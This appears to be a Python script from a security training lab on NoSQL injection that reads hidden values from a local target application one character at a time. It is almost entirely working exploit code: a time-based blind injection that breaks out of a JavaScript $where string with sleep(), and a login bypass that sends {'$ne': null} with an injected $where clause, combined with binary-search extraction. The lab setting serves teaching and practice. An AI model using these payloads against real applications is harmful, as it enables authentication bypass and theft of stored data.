#!/usr/bin/env python3
"""Reads the value of a JavaScript expression out of Sawhorse, one character at a time.

    python3 labs/nosql-injection/scripts/read.py newsletter 'this.door_code'
    python3 labs/nosql-injection/scripts/read.py committee "Object.keys(this).join(',')"
    python3 labs/nosql-injection/scripts/read.py committee 'this.spare_words[0]'

Two rooms run JavaScript on a document of the database and never show the result. Each of
them still answers a question that can be put as "is this true?":

    newsletter   the page is slow when it is true (sleep), and says the same either way
    committee    the sign-in answers 200 when it is true and 401 when it is not

With a yes or a no, a text is read by halving: is it longer than 32 characters? Is the code
of its first character above 79? Seven questions per character. Standard library only.
"""
import argparse
import json
import sys
import time
import urllib.error
import urllib.parse
import urllib.request


def send(url, body, headers):
    """Sends one POST. Returns the status and how long the answer took."""
    request = urllib.request.Request(url, data=body, headers=headers, method="POST")
    started = time.monotonic()
    try:
        with urllib.request.urlopen(request, timeout=30) as reply:
            reply.read()
            status = reply.status
    except urllib.error.HTTPError as problem:
        problem.read()
        status = problem.code
    return status, time.monotonic() - started


def newsletter(base, member, pause):
    """The member number is pasted into  this.number == '...'  and the page says nothing."""
    def ask(condition):
        number = "%s' && (%s) && sleep(%d) && '1'=='1" % (member, condition, pause)
        body = urllib.parse.urlencode({"number": number}).encode()
        _, seconds = send(base + "/newsletter", body, {"Content-Type": "application/x-www-form-urlencoded"})
        return seconds > pause / 1000 * 0.7
    return ask


def committee(base, user):
    """The whole body is the filter, so a $where of ours decides whether the sign-in matches."""
    def ask(condition):
        body = json.dumps({"username": user, "password": {"$ne": None}, "$where": condition}).encode()
        status, _ = send(base + "/api/committee/login", body, {"Content-Type": "application/json"})
        return status == 200
    return ask


def smallest(ask_greater, low, high):
    """The value n between low and high for which "is it greater than n?" first says no."""
    while low < high:
        middle = (low + high) // 2
        if ask_greater(middle):
            low = middle + 1
        else:
            high = middle
    return low


def main():
    parser = argparse.ArgumentParser(description="Read a JavaScript expression through a yes/no answer.")
    parser.add_argument("room", choices=["newsletter", "committee"])
    parser.add_argument("expression", help="JavaScript that gives a text, for example this.door_code")
    parser.add_argument("--url", default="http://127.0.0.1:8380")
    parser.add_argument("--member", default="M-0001", help="newsletter: the member whose record is read")
    parser.add_argument("--user", default="rowan", help="committee: the officer whose record is read")
    parser.add_argument("--pause", type=int, default=400, help="newsletter: milliseconds a yes takes")
    options = parser.parse_args()

    ask = newsletter(options.url, options.member, options.pause) if options.room == "newsletter" else committee(options.url, options.user)
    if ask("false") or not ask("true"):
        sys.exit("The room does not tell true from false. Is the lab running, and does that member or user exist?")

    text = "String(%s)" % options.expression
    length = smallest(lambda n: ask("%s.length > %d" % (text, n)), 0, 400)
    value = ""
    for position in range(length):
        value += chr(smallest(lambda n: ask("%s.charCodeAt(%d) > %d" % (text, position, n)), 32, 126))
        print("\r" + value, end="", file=sys.stderr, flush=True)
    print(file=sys.stderr)
    # one last question: a slow answer at the wrong moment turns one character into another
    if "'" not in value and "\\" not in value and not ask("%s == '%s'" % (text, value)):
        sys.exit("Read %r, but the room says that is not it. Try again with a longer --pause." % value)
    print(value)


if __name__ == "__main__":
    main()
